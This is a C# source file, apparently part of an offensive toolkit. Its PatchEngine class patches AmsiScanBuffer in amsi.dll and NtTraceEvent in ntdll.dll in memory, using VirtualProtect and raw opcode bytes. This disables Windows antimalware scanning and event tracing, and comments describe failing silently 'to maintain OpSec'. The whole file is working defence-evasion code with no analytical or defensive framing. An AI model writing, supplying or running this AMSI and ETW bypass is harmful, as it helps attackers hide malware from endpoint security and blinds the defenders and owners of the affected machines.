using System;
using System.Runtime.InteropServices;

namespace Injection
{
    public static class PatchEngine
    {
        // Import necessary Win32 APIs
        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Ansi)]
        private static extern IntPtr LoadLibrary(string lpFileName);

        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Ansi)]
        private static extern IntPtr GetProcAddress(IntPtr hModule, string lpProcName);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate bool VirtualProtectDelegate(IntPtr lpAddress, uint dwSize, uint flNewProtect, out uint lpflOldProtect);


        private const uint PAGE_EXECUTE_READWRITE = 0x40;

        public static void PatchAll()
        {
            PatchAmsi();
            PatchEtw();
        }

        private static void PatchAmsi()
        {
            try
            {
                IntPtr amsiPtr = LoadLibrary("amsi.dll");
                if (amsiPtr == IntPtr.Zero) return;

                IntPtr amsiAddress = GetProcAddress(amsiPtr, "AmsiScanBuffer");
                if (amsiAddress == IntPtr.Zero) return;

                // Opcode patch: x64 architecture (mov eax, 0x80070057; ret) -> Error code for invalid arg
                byte[] patchBytes = new byte[] { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };

                // Apply memory patch
                WriteMemory(amsiAddress, patchBytes);
            }
            catch { 
                // Fail silently to maintain OpSec 
            }
        }

        private static void PatchEtw()
        {
            try
            {
                IntPtr ntdllPtr = LoadLibrary("ntdll.dll");
                if (ntdllPtr == IntPtr.Zero) return;

                IntPtr etwAddress = GetProcAddress(ntdllPtr, "NtTraceEvent");
                if (etwAddress == IntPtr.Zero) return;

                // Opcode patch: x64 architecture (ret) -> Instantly exits the tracing event function
                byte[] patchBytes = new byte[] { 0xC3 };

                // Apply memory patch
                WriteMemory(etwAddress, patchBytes);
            }
            catch { 
                // Fail silently 
            }
        }

        private static void WriteMemory(IntPtr targetAddress, byte[] patchBytes)
        {
            // Change page permissions to Read/Write/Execute so we can modify the DLL in memory
            IntPtr pVirtualProtect = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "VirtualProtect");
            VirtualProtectDelegate VirtualProtect = (VirtualProtectDelegate)Marshal.GetDelegateForFunctionPointer(pVirtualProtect, typeof(VirtualProtectDelegate));

            uint oldProtect;
            VirtualProtect(targetAddress, (uint)patchBytes.Length, PAGE_EXECUTE_READWRITE, out oldProtect);

            // Copy our patch bytes into the function prologue
            Marshal.Copy(patchBytes, 0, targetAddress, patchBytes.Length);

            // Restore the original page permissions
            uint tempProtect;
            VirtualProtect(targetAddress, (uint)patchBytes.Length, oldProtect, out tempProtect);
        }
    }
}
